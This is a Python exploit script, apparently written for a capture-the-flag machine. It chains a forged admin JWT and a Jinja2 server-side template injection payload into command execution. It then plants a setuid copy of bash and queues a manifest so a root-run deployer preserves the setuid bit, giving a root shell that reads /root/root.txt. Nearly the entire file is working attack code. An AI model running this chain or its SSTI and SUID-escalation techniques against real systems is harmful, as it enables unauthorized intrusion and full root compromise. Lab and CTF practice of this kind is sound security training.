#!/usr/bin/env python3
"""Flag-2 chain v3: make the COPY SOURCE suid (mode carries ModeSetuid), let the
root ink-deployer `copy` preserve that mode onto a root-owned dest => SUID-root
bash => read /root/root.txt. Driven over admin SSTI RCE."""
import json, time, base64, importlib.util
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)
H = "app.journal.secdojo"; FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}", "context": {"c": cmd}})
    _, b = mf.http("POST", "/admin/template/preview", H,
                   {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try: return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception: return b.decode("latin1")

manifest = '''name: "pwn3"
version: "1.0.0"
actions:
  - type: copy
    src: /opt/inkdrop/deploy/bash3
    dest: /opt/inkdrop/rootbash3
'''
b_man = base64.b64encode(manifest.encode()).decode()

print("[*] stage SUID source bash3 (SUID-inkdrop for now)")
print(ssti("cp /bin/bash /opt/inkdrop/deploy/bash3 && chmod 4755 /opt/inkdrop/deploy/bash3 && ls -la /opt/inkdrop/deploy/bash3"))
print("[*] queue copy-only manifest")
print(ssti(f"echo {b_man} | base64 -d > /opt/inkdrop/deploy/queue/pwn3.yaml && echo queued"))

flag = None
for i in range(13):
    time.sleep(10)
    out = ssti("/opt/inkdrop/rootbash3 -p -c 'id; cat /root/root.txt' 2>&1")
    print(f"  t+{(i+1)*10}s: {out.strip()[:140]}")
    if "flag_" in out:
        flag = out; break
    if i in (7, 11):
        print("   rootbash3:", ssti("ls -la /opt/inkdrop/rootbash3 2>&1").strip())
        print("   log:", ssti("tail -2 /var/log/ink-deployer.log 2>&1").strip())

print("\n===== RESULT =====")
if flag:
    print(flag.strip())
else:
    print(ssti("ls -la /opt/inkdrop/rootbash3 2>&1; tail -4 /var/log/ink-deployer.log 2>&1"))
